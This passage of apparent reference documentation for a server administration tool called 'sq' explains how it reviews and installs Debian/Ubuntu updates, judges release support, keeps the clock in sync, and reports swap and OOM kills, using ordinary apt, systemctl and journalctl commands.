| apt can't work out the updates (a broken source, unmet dependencies) | `✗` with apt's message: until it is fixed nothing is upgraded, by hand or automatically. Fix `sudo apt-get -f install` for unmet dependencies |
| The apt sources name another release than the installed one (`trixie` on a Debian 12, `stable` after a new release came out, or unstable, `sid`) | `✗`: `upgrade` refuses, because it would replace a part of the system and leave the rest without security updates. Both ways out are named: on to the new release (`sq linux updates release`), or back (the `sed` command for the source files) |
| Another release (Debian unstable too) was **added** to the sources and apt prefers its packages | `✗`, fix: a pin in `/etc/apt/preferences.d/` that ranks it lower, for single packages with `apt install -t`. A second release that is pinned low already is fine and not mentioned |
| Pending security updates | `✗`, fix: `sq linux updates upgrade`. `⚠` while unattended-upgrades works and has not run since they came out |
| Updates from third-party sources (Docker's repository, …) | `⚠` with the versions, same fix: these sources don't mark security fixes, and nothing installs them by itself |
| Other updates of the distribution | `·`. A new point release is `⚠` when unattended-upgrades doesn't install it |
| Package lists older than 7 days, or never downloaded | `⚠`, same fix. Never downloaded is `·` on a server that was set up in the last two days, and in an application container |
| Nothing pending, and nothing speaks against it | `✓ all packages up to date (package lists from today)` |
| A security fix is in apt's lists, but `APT::Default-Release` or a pin ranks it below the installed version | `✗` with the packages, the setting and its file; the fix is a `sed` command when the setting is one line. `⚠` when nothing is missing yet, or for a package that has a pin of its own |
| Packages on hold that miss a security fix | `⚠` for each, with `old → new` and the command: `sudo apt-mark unhold curl libcurl4 && sudo apt-get install --only-upgrade curl libcurl4`. Packages on hold that only move together are named together |
| A security fix that apt keeps back | `⚠` for each, with what stands in the way. The command is a `fix:` line only when it removes nothing |
| Packages of the previous release are still installed although this one has newer ones (a release upgrade that stopped halfway) | `✗` from five packages on, `⚠` below, fix: `sudo apt full-upgrade` |
| The kernel gets no updates: `linux-image-<version>` is installed, but no package that brings the next one (`linux-image-amd64`, `linux-image-generic`). Every kernel is a package of its own, and whoever purges a bad one takes that package along: apt has nothing to offer then, for ever | `⚠`, fix: `sudo apt install linux-image-amd64` (the one that fits the running kernel). Not in a container |
| A container engine, a database, `openssh-server`, `sudo` or `unattended-upgrades` that no apt source offers any more | `⚠` for each: nothing updates it. A release upgrade switches third-party sources off, and they stay off |
| Other packages that no source offers (installed from a file, left over from an older release) | `·`, and the `✓` for "up to date" names them as the exception. Not old kernels, and not what `clean` would remove |
| Other packages on hold or kept back, phased updates, fixes that only come with Ubuntu Pro (from `pro security-status`) | `·` |
| No security archive among the apt sources (on a supported release) | `✗` with the line to add: security updates do not reach this server, or on Debian only months later with a point release. On Ubuntu `⚠` while `noble-updates` is among them: every security fix is in there too, but nothing marks it as one, and unattended-upgrades does not install it from there |
| A source was never downloaded | `✗` for the security archive, `⚠` for another one, fix: `sudo apt-get update`, which says why |
| The security archive's list is over 7 days old while other lists are fresh | `⚠`: `apt-get update` isn't reaching it |
| A Debian release past its end of life (no paid ELTS source) still uses `security.debian.org` / `deb.debian.org/debian-security` | `⚠`: Debian moves such a release's files to `archive.debian.org` while the old package list still names them, so installing one of its security updates fails with `404 Not Found` (seen with Debian 11 after 2026-08-31). The fix is the command that changes the address; the archive gets no new fixes, so the lasting one is `sq linux updates release` |
| Reboot required (a newer kernel is installed, or `/run/reboot-required`) | `⚠` with the containers that would not come back, fix: `sudo reboot`. No fix while an installation is not finished: a kernel that is only half there may not start |
| Services still run code an update replaced | `⚠` with the units, fix: `sudo systemctl restart <units>`, or `sudo reboot` when there are more than four, when one of them can't be restarted by hand (systemd, dbus, polkit, getty; `lxcfs` would take `/proc/meminfo` and the like away from every running container; the boot scripts of `rc-local` and cloud-init would run a second time), or when it carries your connection (network, VPN, routing). Docker gets a line of its own that says what its restart does to the containers (containerd too, where `docker.service` requires it). Not shown while a reboot is pending anyway |
| A program that cron, atd or another service started, and that a restart of the service doesn't end (`KillMode=process`; `old-code-running:cron`) | `⚠` `python3 (process 812), started by cron, still runs code an update replaced on disk, without its fix`. Without a `fix:`: a restart of cron changes nothing there. What an `@reboot` line started has to be ended and started again by hand |
| A job of a timer that is at work at this moment (a backup, apt's own) | `·` it ends by itself; a restart would cut it short. That a timer starts it is enough, whatever `Type=` its service has. When it has been running for more than 3 days, it can also be a service that a timer keeps alive: `⚠` (`old-code-running:<unit>`), with what a restart does to either, and without a `fix:` |
| A container engine, a database, a program or library that is in use right now, or `openssh-server`, `sudo`, `unattended-upgrades` counts as unused for apt | `⚠` any `apt autoremove` would remove it, fix: `sudo apt-mark manual <packages>` |
| Unused packages, apt cache over 500M | `·` |
| Release support | see below |

**Will the next security update install itself?** That unattended-upgrades is "enabled" proves little, so sq follows the whole way and names the first thing that is in it:

| unattended-upgrades | Result |
| :--- | :--- |
| Not installed, or switched off by `APT::Periodic::Enable`, `Update-Package-Lists` or `Unattended-Upgrade` | `⚠` with the setting, fix: `sq linux updates update`. When a file that apt reads after sq's has the last word, that file is named instead |
| Its patterns (`Origins-Pattern`, `Allowed-Origins`) don't match the security archive of this release: typical for a `50unattended-upgrades` kept from an older release | `✗` it runs every day and never installs a security update, fix: `sq linux updates update` adds the pattern |
| `apt-daily.timer` (refreshes the lists) or `apt-daily-upgrade.timer` (installs) is stopped, disabled or masked, or the service it starts is masked | `⚠`, fix: `sq linux updates update` |
| Its last run ended with an error (from its log; without root, from apt's stamps) | `⚠` with the error and where to look. Three things don't count: a run that only met another package tool at work, a run that only downloads (apt's daily job starts one with every refresh, and it ends without a result), and an error about the list of mirrors on Debian's cloud images, after which it installs everything |
| No run for more than 7 days, or never one | `⚠` with where to look. Not on a server that was set up in the last two days or has just started |
| Only while the server shuts down, only every few weeks, only the packages of a whitelist | `⚠`. The weeks are repaired by `sq linux updates update`, or the file that sets them is named |
| All of that is fine | `✓ security updates install themselves: unattended-upgrades is on, last run today`. When no fix can reach it for another reason (no security archive, a release past its end, old lists), it is `· unattended-upgrades is on (last run today), but …` |
| No systemd and no recent run; a configuration only root may read | `·` not checked |
| An application container (Docker, Podman) without it | `·` it gets its updates with a new image |
| Blacklist (the `✓` above names it as the exception), install days, auto-reboot, sources that are not updated automatically | `·` |

sq only knows apt's own way to start it. When that is switched off and the last run is recent all the same, it adds that this is fine if a job of your own (cron) does it.

**Release support** is one finding, from sq's built-in table merged with the host's `distro-info-data` (`/usr/share/distro-info/debian.csv` / `ubuntu.csv`). For a date both know, the later one wins: support dates only ever get extended.

- `✓` regular security support with more than 180 days left; names a newer release when there is one.
- `·` Debian in LTS (`… is in LTS: security updates until 2028-06-30, from Debian's LTS team. Debian 13 is out: sq linux updates release explains the upgrade`). `⚠` within 180 days of its end.
- `·` covered by paid extended support (Freexian ELTS, Ubuntu Pro ESM) when an apt source for it is configured; `⚠` within 180 days of its end.
- `⚠` a development release (testing / unstable).
- `✗` end of life, with the upgrade path (`one release at a time: skipping one is not supported`) and, where it exists, who still sells updates for it.

Built-in dates (checked against debian.org and distro-info-data in 2026-12):

| Release | Released | Security support until | LTS until | Paid ELTS until |
| :--- | :--- | :--- | :--- | :--- |
| Debian 11 bullseye | 2021-08-14 | 2024-08-14 | 2026-08-31 | 2031-06-30 |
| Debian 12 bookworm | 2023-06-10 | 2026-07-11 | 2028-06-30 | 2033-06-30 |
| Debian 13 trixie | 2025-08-09 | 2028-08-09 | 2030-06-30 | 2035-06-30 |

Ubuntu LTS releases 20.04–26.04 are built in as well (standard support and ESM); interim releases come from `distro-info-data`.

### `sq linux updates upgrade [--all] [-y] [--dry-run]`: install this release's updates

1. Waits up to 2 minutes when another package tool is at work (unattended-upgrades, another `apt`), and stops when it still is. Stops as well when an earlier installation was cut off: `sudo dpkg --configure -a` first.
2. Refreshes the package lists: `sudo apt-get -o APT::Update::Error-Mode=any update`. Without that option apt only warns about a source it can't reach and ends with exit code 0. sq names each source that failed with the reason in plain words (`trixie-security from deb.debian.org was not refreshed: it cannot be reached`) and goes on with the others: a vendor's server that is down doesn't hold back the updates of the distribution. When no source could be refreshed, it stops. A script that apt starts with every refresh (`APT::Update::Post-Invoke`) and that fails makes apt end with an error although the lists are there: sq names it and goes on.
3. **Refuses when the sources name another release** (`trixie` on a Debian 12, a `stable` that moved on): `apt-get upgrade` would take what installs without removing anything and leave the rest behind, on a release without security updates. sq says how to go back and how to move on completely.
4. Shows the **preview**: every package with its version change, security first, then what the upgrade does to the running server, and what stays behind (on hold, kept back, hidden by a pin). With nothing to install, it says `✓ nothing to upgrade` only when that means up to date.
5. Asks `upgrade now? [y/N]`, and looks once more: apt installs what it offers at that moment, and its daily job may have refreshed the lists while the question was open. When something else would be installed than what was shown, sq shows the new list and asks again.
6. Runs `sudo apt-get … upgrade --with-new-pkgs -y`, with two options: `DPkg::Lock::Timeout=120` lets apt wait for another package tool, and `--fix-missing` (only when third-party packages are among the updates) lets it leave out a package that can't be downloaded. With `-y` it runs non-interactively and keeps your modified config files (`--force-confdef --force-confold`).
7. **Compares the server with before:** failed services, services that ran and have stopped or are started over and over, running containers, and open ports. Services get up to 20 seconds to come back. `✓ runs as before the upgrade: no failed service, 6 container(s) running, 14 open port(s)`, or `✗ worse than before the upgrade:` with one line and the command to look at it for each. A container that was stopped before and runs now, because Docker restarted and its restart policy says so, gets a `⚠` with the command that stops it for good. After an upgrade that takes longer than sudo remembers your password, it asks once more; what could not be compared is named.
8. Reports what is left to do: a needed reboot, services that still run replaced code (with the restart command), packages still pending, and unused packages.

When apt fails, sq looks at what it left behind before it gives advice: how many packages got their new version, which ones did not finish (`sudo dpkg --configure -a`, after the reason is solved), a filesystem that is full, another package tool that installs something at the same time. `Failed to fetch … 404 Not Found` changed nothing (apt downloads every package before it installs one): on a Debian release past its end of life sq gives the command that switches to `archive.debian.org`, otherwise a mirror can be mid-update, so run it again later.

**Exit code** for scripts: `0` when everything that could be installed is installed. `1` when a source of the distribution could not be refreshed (the updates of the others are installed anyway), when no source could be, when the sources name another release, when apt failed, or when an earlier installation is not finished. A third-party source that fails, a package its server doesn't deliver, or a failing script of step 2 is a `⚠` with exit code 0. What the comparison finds doesn't change the exit code.

`upgrade --dry-run` shows the same preview from the package lists already downloaded and changes nothing: it is the way to look before deciding. It ends with `1` too when the upgrade would refuse or apt can't work it out.

```text
updates  preview from the package lists already downloaded (today)
8 package(s) to upgrade: 8 security · 0 other
  security
    libc6               2.36-9+deb12u14 → 2.36-9+deb12u15
    libc-bin            2.36-9+deb12u14 → 2.36-9+deb12u15
    libpam0g            1.5.2-6+deb12u2 → 1.5.2-6+deb12u3
    …
    zlib1g              1:1.2.13.dfsg-1 → 1:1.2.13.dfsg-1+deb12u1

what this upgrade does
  ⚠ libc6, the C library every program uses, is updated: running services keep the old code in
    memory until they restart. A reboot afterwards is the simple way to make everything use the fix
  · 6 libraries are updated (libpam0g, libpam-modules-bin, libpam-modules, libpam-runtime, … (+2)):
    nothing restarts by itself, so running services keep the old code in memory until they restart.
    After the upgrade sq lists the services that still run it
  after it: reboot the server (sudo reboot) to finish

would run: sudo apt-get -o APT::Update::Error-Mode=any update then sudo apt-get -o DPkg::Lock::Timeout=120 upgrade --with-new-pkgs -y
dry run: nothing changed
```

- **The list:** `name  old → new`, security fixes first. Packages that come in new (`new <version>`: the next kernel, and what the others need) are a group of their own: they fix nothing that is installed, so they never count as security updates. A new **major** version is highlighted. Each group shows its first 40 packages; `--all` lists every one.
- **What this upgrade does** (`⚠` needs a follow-up or can leave something down; `·` is brief and heals itself):

  | When the upgrade contains | sq says |
  | :--- | :--- |
  | A new kernel package of the running flavor | `⚠` it is installed next to the running one and starts at the next reboot; until then the server keeps running the old kernel, without its fixes |
  | The running kernel's own package (replaced in place) | `⚠` takes effect after a reboot; modules not loaded yet may fail to load until then |
  | `libc6` | `⚠` every program uses it; running services keep the old code until they restart: reboot afterwards |
  | A package that asks for a reboot: `dbus`, on Ubuntu 22.04 also NetworkManager and (without `needrestart`) OpenSSL | `⚠` what runs now keeps using the old version until a reboot. sq reads it from the package's own install script |
  | New microcode for the processor (`intel-microcode`, `amd64-microcode`), not in a virtual machine or a container | `⚠` it is loaded at the next boot, and its fixes are missing until then |
  | Docker | What the package really does, see below |
  | A new major version of any package (`27 → 28`) | `⚠` it can change behavior, configuration or data formats: read its release notes first. `sudo apt-mark hold <package>` leaves one out |
  | A database server (PostgreSQL, MariaDB, MySQL, Redis, Valkey, MongoDB) | `·` it restarts; connections drop for a few seconds |
  | A web server (nginx, Apache, HAProxy, Caddy, Varnish) | `·` it restarts; requests fail for a moment |
  | `openssh-server` | `·` sshd restarts; your open session stays connected |
  | Shared libraries (`libssl3`, `zlib1g`, …) | `·` nothing restarts by itself; after the upgrade sq lists the services that still run the old code |
  | The same, with `needrestart` installed | `·` what it does here: on Ubuntu 24.04 and later it restarts those services by itself without asking, databases and web servers too (not Docker, dbus or the network), and sq names the setting that only lists them. On Debian and Ubuntu 22.04 it asks which ones to restart. Your own setting in `/etc/needrestart` counts |
  | `systemd` | `·` it re-executes itself in place, services keep running |
  | `base-files` with a new point release | `·` `this is a point release: 12.14 → 12.15. Still the same release … it is not a release upgrade` |
  | Packages from third-party sources | `·` with the source's name: not tested by your distribution |
  | Packages that come in new, as dependencies | `·` |

- **Docker:** `docker-ce` restarts the daemon, and every container stops with it unless live-restore is on (which only covers patch updates). sq names the containers that would stay stopped, the ones whose restart policy is not `always` or `unless-stopped`, and how to give them one; a container that was started with `--rm` can't have one, and is gone. It also names the **stopped** ones that Docker starts then (restart policy `always`, see [`docker review`](#sq-linux-docker-review)). Debian's `docker.io` doesn't restart the daemon: the old version runs on until you restart it. Ubuntu's `docker.io` asks, and "no" is the default (also with `-y`). `containerd.io` restarts alone: containers and Docker are not affected, except where `docker.service` requires it (packages from 2021).
- **`after it:`** one line that sums it up: `reboot the server (sudo reboot) to finish`, `no reboot is needed for it; sq lists the services that still run old code`, or `no reboot needed`.

### `sq linux updates release`: should this server move to the next release?

Read-only. It answers three questions: how long this release is still supported, what the upgrade to the next one changes **on this server**, and whether the server is ready for it.

```text
release Debian GNU/Linux 12 (bookworm)
  this server       Debian 12.15 (bookworm), released 2023-06-10
  security updates  until 2028-06-30 (565 days left) · in LTS since 2026-07-11
  newest release    Debian 13 (trixie), released 2025-08-09 · security updates until 2028-08-09, LTS until 2030-06-30

update or upgrade?
  update  sq linux updates upgrade installs the fixes of Debian 12: the same versions of everything,
          patched. Minutes, low risk, and needed whatever you decide about the upgrade
  upgrade moving to Debian 13 replaces nearly all of the 213 installed packages with new versions in
          one go. Services restart on the way and it ends with a reboot, so it needs a maintenance
          window; the only way back is a snapshot or backup taken before. sq does not run it: it tells
          you what happens, you decide
  advice  no hurry: updating keeps this server secure until 2028-06-30 (565 days). Debian 13 has been
          out for 16 months, so its early problems are fixed: upgrade when you have a quiet
          maintenance window, and well before that date

what changes with Debian 13  of what is installed on this server
  glibc         2.36 → 2.41
  systemd       252 → 257
  OpenSSH       9.2p1 → 10.0p1
  …

know before you upgrade
  · /tmp moves into memory (tmpfs) from the first reboot: …
  …

is this server ready?
  ⚠ 8 update(s) of Debian 12 are not installed yet: an upgrade must start from a fully updated system
  ✓ 51.5G free on /
  fix: sq linux updates upgrade

how to upgrade  when you decide to; sq does not run these for you
  1. take a snapshot of the server, or a backup you know how to restore …
  …
```

- **Where the server stands:** the release with its point release, the support dates with the days left, the newest release, and the upgrade path when the server is more than one release behind (`Debian 11 → 12 → 13`, one release at a time).
- **`advice`** weighs the days of security updates left against the age of the next release:

  | Situation | Advice |
  | :--- | :--- |
  | No security updates anymore | `upgrade now` (red) |
  | Security updates end within 180 days | `upgrade soon`: pick a maintenance window now |
  | The next release is under 60 days old | `wait`: a new release has early problems that its first point release fixes |
  | Under a year of updates left | `plan it`: pick a window in the coming months |
  | Otherwise | `no hurry`: upgrade in a quiet maintenance window, well before the end date |
  | This is the newest release | `nothing to decide`: keep updating |

- **What changes** lists the version jumps of what is installed here only (kernel, glibc, systemd, OpenSSH, OpenSSL, Python, PostgreSQL, MariaDB, PHP, nginx, Postfix, Exim, Samba, BIND, OpenJDK, GCC, Docker). A container has no kernel row: it runs its host's kernel.
- **Know before you upgrade** holds the notes of Debian's release notes that apply to this server, `⚠` when one needs an action first or can leave something down. sq checks the host for each one (installed packages, also those on hold, `/etc/crypttab`, the architecture and boot mode, DSA keys in `authorized_keys`, `~/.pam_environment` files, `/etc/sysctl.conf`, `/etc/fstab`, the timezone, the memory size, running containers and their restart policies), so a note about software that isn't installed is not shown. Notes exist for Debian 11 → 12 and 12 → 13. Examples for 12 → 13: `/tmp` moves into memory (tmpfs); `/etc/sysctl.conf` is no longer read at boot; DSA keys stop working with OpenSSH 10; MariaDB only upgrades reliably after a clean shutdown; PostgreSQL data stays on the old version until you move it with `pg_upgradecluster`; Python virtual environments must be recreated; kernel modules built with DKMS must build again; containers without a restart policy stay stopped; `last`, `lastb` and `lastlog` are gone.
- **Is this server ready?** The checks of Debian's upgrade guide, answered for this server:

  | Check | Result |
  | :--- | :--- |
  | The next release dropped this architecture (i386, mipsel, mips64el with Debian 13) | `✗` do not upgrade this system |
  | More than one release behind | `⚠` one release at a time, with a reboot and a check after each |
  | dpkg is in a broken state, or apt can't work out updates | `✗` |
  | The sources name the next release already | `⚠` whether the last updates of this one are installed can't be told any more, with the way back to install them first |
  | Updates of the current release are pending | `⚠`, fix: `sq linux updates upgrade` (`✓ Debian 12 is fully updated, at 12.15` otherwise) |
  | Nothing is pending, but something speaks against "up to date" (old or missing lists, a security fix on hold, kept back or hidden by a pin) | `⚠` it may not be fully updated, with the reason, same fix |
  | The kernel gets no updates (see `review`) | `⚠`: the upgrade would leave the server on the old release's kernel, fix: `sudo apt install linux-image-amd64` |
  | A reboot is pending | `⚠`, fix: `sudo reboot` |
  | Packages on hold | `⚠` (a release upgrade can't replace them), fix: `sudo apt-mark unhold …` |
  | A container engine or a database came in with another package, so apt counts it as automatic | `⚠` once the upgrade drops that other package, the clean-up removes both, fix: `sudo apt-mark manual …` |
  | Third-party sources, backports | `⚠` each must offer packages for the new release, or be disabled |
  | Installed packages that no source offers | `·` the upgrade doesn't update them and they can block it |
  | Under 3G free on the filesystems of `/`, `/var` or `/usr` | `⚠` (`✓ 51.5G free on /` otherwise): a release upgrade downloads most of the system again and unpacks it. When `/boot` is a partition of its own, Debian 13 needs it at least 768 MB big with about 300 MB free |
  | An `openssh-server` version with the bug that can lock you out of an interrupted upgrade over SSH | `⚠` update it first |
  | Connected over SSH | `·` run it inside tmux or screen, with your provider's console ready |
  | A container | `·` it uses its host's kernel, which this upgrade doesn't change |

- **How to upgrade** numbers the steps of Debian's guide with this server's files and names filled in: snapshot → install every update and reboot → `sudo apt-mark manual …` for the container engines and databases from the table above → tmux → switch the sources (`sudo sed -i 's/bookworm/trixie/g' <the files that name it>`) → `apt update`, `apt upgrade --without-new-pkgs`, `apt full-upgrade` → what this server needs before the reboot → reboot → clean up (`sq linux updates clean`, `apt list '?obsolete'`, `apt modernize-sources` on Debian 13, `sq linux review`). It ends with the link to Debian's full guide. The settings sq wrote live in files of their own (drop-ins, ufw's rules), which the upgrade leaves alone.
- **Debian 11** is past its end of life, and its last security updates are on `archive.debian.org` now. The briefing installs them from there first, and goes back to `deb.debian.org` when it switches the sources: the archive doesn't have the new release.
- **Ubuntu** upgrades with its own tool: the briefing shows the support dates, the advice, the readiness checks, and `sudo do-release-upgrade`. Version tables and release notes are built in for Debian only.

### `sq linux updates update [--auto-reboot yes|no] [--reboot-time HH:MM]`

Makes security updates install themselves:

- installs `unattended-upgrades` if it is missing;
- writes `/etc/apt/apt.conf.d/52sq-auto-upgrades` with the three switches of apt's daily job (`APT::Periodic::Enable`, `Update-Package-Lists`, `Unattended-Upgrade`, all `"1"`), `Automatic-Reboot`, and an optional `Automatic-Reboot-Time`;
- adds an `Origins-Pattern` line to it when the patterns of the other files don't match the security archive of this release;
- unmasks and starts `apt-daily.timer` and `apt-daily-upgrade.timer` when they are off, and unmasks the services they start.

Then it reads the effective settings again. When a file that apt reads later still wins (a later name in `/etc/apt/apt.conf.d`, or `/etc/apt/apt.conf`), sq names it and ends with exit code 1.

An **automatic reboot** happens only when an installed update asks for it: on Debian a new kernel or dbus, on Ubuntu also the C library. Other libraries (OpenSSL, and libc on Debian) mostly don't ask, so services keep the old code until they restart; `review` lists them. unattended-upgrades only installs from the distribution's archives: updates of third-party sources (Docker's repository) still need `sq linux updates upgrade`.

### `sq linux updates clean [--autoremove yes|no] [--cache yes|no]`

`sudo apt-get autoremove` (old kernels too, never the running one) and `sudo apt-get clean`. Each step is asked only when it has something to remove, and every package is named before you agree.

"Unused" only means that no other package asks for it any longer: a Docker that came in with `docker-compose` is unused by that rule, with every container running. The library a program from outside apt has loaded (a Python venv, something in `/opt` or `/usr/local`) is unused as well: that program would run on, and not start any more. So **container engines, databases, programs and libraries that are in use right now, and what you can't do without** (`openssh-server`, `sudo`, `unattended-upgrades`) are never removed: sq marks them as wanted (`sudo apt-mark manual …`), which also protects them from any later `apt autoremove`. Nothing is purged (`APT::Get::Purge=false`): settings and data stay, because purging `docker.io` would delete every image and volume, and purging a database its data. When the list has changed between your answer and the clean-up, sq stops and shows the new one next time.

- **In use:** the programs and libraries every process has loaded (`/proc/<pid>/maps`, needs root for other accounts' processes). Where a library is installed for two architectures (`libxml2:i386` on a game server), the files of both count. Processes in containers count only for programs of the host: their libraries are those of their image.
- **Kept for now:** after an update or a release upgrade, programs run on with the old code until they restart, and hold libraries only that old version needs. sq keeps those this time without marking them, and names the programs: after their restart (or a reboot) the next clean-up decides again.
- Another package tool at work: sq waits up to 2 minutes for it, then stops.

---

## 9. Topic: `time` (clock sync & timezone)

TLS certificates, TOTP codes, log timestamps, and cron depend on a correct clock. Debian runs systemd-timesyncd (most images) or chrony (cloud images; Google Cloud syncs from the metadata server).

sq recognizes six time daemons: chrony, ntpd-rs, systemd-timesyncd, ntpsec, ntp, and openntpd. *Installed* means its unit file exists and isn't masked (`systemctl list-unit-files`); *running* means the unit is active. When two are there, the one that is enabled at boot comes first, then the order above. A unit that is only another name of one of them isn't counted twice: `ntpsec.service` carries `Alias=ntp.service`, which an older systemd lists as a unit of its own.

**How far the clock is off.** "Synchronized" alone doesn't say that the time is right. chrony corrects a large error slowly, openntpd by about 2 seconds per hour, and the kernel's flag stays set for hours after the last time server is gone. The running daemon knows the error it measured last, so sq asks it. sq itself contacts no time server.

| Daemon | Asked with | The number is |
| :--- | :--- | :--- |
| chrony | `chronyc -c -n tracking` | what is left to correct |
| ntpd-rs | `ntp-ctl status` | the middle one of its sources: one wrong server doesn't make the clock wrong |
| systemd-timesyncd | `timedatectl timesync-status` | the error it found at its last measurement. It corrects that right away, so a large number means that the clock runs away between two measurements |
| ntpsec, ntp | `ntpq -n -c 'rv 0 leap,refid,offset,reftime'` | the clock's offset |
| openntpd | `ntpctl -s status` | what is left to correct; no number once it is done. Only root may ask |

**When a server answered last.** chrony, ntpsec and ntp go on saying "synchronized" as long as they run, also when no server has answered for days (a firewall rule for outgoing traffic, a server name that is gone). So sq also reads the time of the last answer. It believes them as long as the kernel's flag is set, which lapses about 9 hours after the last measurement, or when the last answer is less than 3 hours old. The other daemons take their "yes" back by themselves. A daemon that gives out **this server's own time** (`local` in `chrony.conf`, `orphan` or a local clock in `ntp.conf`) is not synchronized either: nothing keeps that clock right.

- **`show`:** local time, timezone, and hardware clock from `timedatectl show`; the running sync service; its server and offset; synchronized; when a server answered last (where the daemon tells it).
- **`review`:**
  - `✗` no sync service runs, fix: `sq linux time update`. When a daemon is installed but stopped, the message names it: `no time sync service runs (ntpsec is installed but stopped)`.
  - `✓` `clock synchronized by <service> from <server> (3 ms off)`, or `⚠` a service runs but the clock isn't synchronized (just booted, or outgoing UDP 123 is blocked; chrony servers set with `nts`, Ubuntu's default since 25.10, also need outgoing TCP 4460). The line says what is known: `the last answer of a time server came 2 days ago: nothing keeps the clock right since`, or `gives out this server's own time`. A daemon's "no" always counts; chrony without `rtcsync` never sets the kernel's flag (`NTPSynchronized`), so there its last answer decides.
  - `⚠` `the clock is 4.2 s off (chrony from 192.0.2.1)` from 1 second on: log times no longer match other servers, and one-time codes come close to their limit. `✗` from 1 minute on: one-time codes are refused, TLS certificates can look expired or not valid yet. The way out sets the clock at once: `sudo chronyc makestep` for chrony, `sudo systemctl restart <unit>` for ntpd-rs, ntpsec and ntp, `-s` in `/etc/default/openntpd` for openntpd. The clock then jumps once: a cron job in that gap is skipped or runs twice.
  - systemd-timesyncd gets `⚠` at most (`the clock runs away between two measurements: …`), because it has corrected the error already. This happens on a virtual machine that was paused or moved. Its first measurement after the start is `·`: a server that boots with a wrong clock is set right at that moment.
  - `·` not checked, when nobody could tell how far the clock is off: the daemon didn't answer, has not measured yet, or only tells root (openntpd).
  - `⚠` several sync services at once, fix: `sudo systemctl disable --now <the others>` (the one that is enabled at boot is kept, then the order above decides).
  - `⚠` a sync service runs now but isn't enabled: after a reboot nothing keeps the clock in sync. Fix: `sudo systemctl enable <unit>`.
  - `⚠` hardware clock in local time, fix: `sudo timedatectl set-local-rtc 0`.
  - `·` the timezone.
  - **Containers** (docker, lxc, openvz; see [OS Behavior](#os-behavior)): the host keeps the clock and sync services don't run there, so a missing sync service is `·` and `update` leaves sync alone.
- **`update [--timezone <tz>] [--sync yes|no]`:**
  - `timedatectl set-timezone <tz>` when it changes (default: the current timezone), then `systemctl restart` for those of `cron`, `rsyslog` and `fail2ban` that run. They learn the zone only when they start. Cron would run its jobs by the old one until its next restart, maybe weeks later (up to Debian 11 and Ubuntu 22.04; newer ones notice). rsyslog and fail2ban have to change together: with the log in one zone and its reader in the other, every line looks hours old, and nobody is banned any more. Running cron jobs go on, and fail2ban puts its bans back. Other programs that run already may keep the old zone until they are restarted; sq says so. `sq linux history undo` brings the old zone back and restarts the same services.
  - When no sync service runs (`--sync`, default `yes`), sq starts the daemon that is **installed**: `timedatectl set-ntp true` for systemd-timesyncd, `systemctl enable --now <unit>` for any other. Only when none is installed does it install systemd-timesyncd. It never installs or starts a second one: most packages exclude each other, so apt would remove the daemon that is there. ntpd-rs doesn't take part in that, and starting one of the two stops the other.
  - `systemctl enable <unit>` for a daemon that runs but isn't enabled at boot.
  - `timedatectl set-local-rtc 0` when the hardware clock is in local time.
  - A running time daemon is kept as it is.
- **Root:** `show` and `review` need it only for openntpd's status, so nobody is asked for the sudo password with any other daemon. `--no-sudo` skips it there too.

---

## 10. Topic: `memory` (RAM, swap & OOM kills)

Without swap, a server that runs out of memory has the kernel kill a process at once, often the database. A small swapfile with a low `vm.swappiness` is a safety net: idle pages move out, and a spike slows things down instead of killing a process.

- **`show`:**
  - RAM total and available (`/proc/meminfo`), swap devices (`/proc/swaps`; zram is marked as `compressed, in RAM`), and `vm.swappiness`. When more than a quarter of the swap is in use, or programs wait for memory, also how much is read back from swap and written to it (`swap in use now: 5.0M/s read back, 1.0M/s written`, measured over one second).
  - On a Kubernetes node: which kind, and whether its kubelet starts with swap on.
  - The last start and how the run before it ended: `2026-12-20 03:14 (4 days ago) · after a clean shutdown`, or `· the server went down without a clean shutdown on 2026-12-20 03:11`.
  - OOM kills since boot (`/proc/vmstat` `oom_kill`; in a container, the kills inside it since it started) and before the last start, with the time of the last one.
  - Memory pressure: the share of the last 5 minutes in which programs waited for memory (`some avg300` of `/proc/pressure/memory`; a container has its own, in `/sys/fs/cgroup/memory.pressure`).
  - The 5 largest processes by resident memory (summed per name), and a table of the last 10 OOM kills: time, process, pid, memory, why (`server out of memory` / `limit 512.0M hit`), and where, with its state now (`container db · running`, `app.service · failed: sudo systemctl restart app.service`).
  - In a container the first row says so: `a container (docker) · memory and swap are set on its host`.
- **`/swapfile` as it is on disk** (its swap signature is read as root with `blkid -p`, because the file is root's alone):

  | State | Meaning | What sq does |
  | :--- | :--- | :--- |
  | Missing | no such file | `update` creates it |
  | Ready | a formatted swap area that is switched off | `update` switches it on as it is (`chmod 600`, `swapon`) |
  | Not a swap file | a creation that did not finish, or another file under that name | never overwritten: `update` refuses and says how to remove it (`sudo rm /swapfile`) |
  | Unchecked | it exists, but its content could not be checked (no root, or no `blkid`) | treated like Ready: `swapon` decides |

- **OOM kills (`show` and `review`).** `/proc/vmstat` only counts them, and starts at zero at every boot. In a container that count is the whole host's, every other container on it included, so sq asks the container's own cgroup instead (`oom_kill` in `/sys/fs/cgroup/memory.events`, counted `since this container started`); when that file isn't there (cgroup v1, or the host's cgroup tree is visible), sq makes no claim about the count. The details come from the kernel's own report in the journal, for this run of the system **and the one before it**: after a crash from lack of memory, the kills that led to it are in the log of the run that crashed.
  - **Source:** `journalctl -k -b 0 -o short-iso --grep 'invoked oom-killer|^oom-kill:|Killed process|^memory: usage|^Total swap = |^Tasks in .* memory.oom.group set'` (and `-b -1`), which needs root, or membership in `adm` / `systemd-journal`.
  - **One kill** is put together from these lines:
    - `<task> invoked oom-killer` starts a report.
    - `memory: usage …, limit 32768kB` gives the cgroup's limit.
    - `Total swap = 0kB` gives the swap the server had then (server-wide OOM only).
    - `oom-kill:constraint=CONSTRAINT_MEMCG|CONSTRAINT_NONE,…,oom_memcg=<cgroup>,task_memcg=<cgroup>,task=…,pid=…` gives the reason and the cgroups.
    - `Killed process <pid> (<name>) … anon-rss:…kB, file-rss:…kB, shmem-rss:…kB` closes the report; the memory is the sum of the three.
    - `Tasks in <cgroup> are going to be killed due to memory.oom.group set` is followed by one more `Killed process` line for each process there: on Kubernetes and in services with `OOMPolicy=kill`, all of them go at once. That is one event and one finding; the other processes are named on its `with` line.
  - **Reason:**
    - `CONSTRAINT_MEMCG` (or `Memory cgroup out of memory:`): a limit was hit, either Docker `--memory` / compose `mem_limit` or systemd `MemoryMax=`.
    - `CONSTRAINT_NONE`: the whole server ran out of RAM and swap.
  - **Where (the cgroup):**
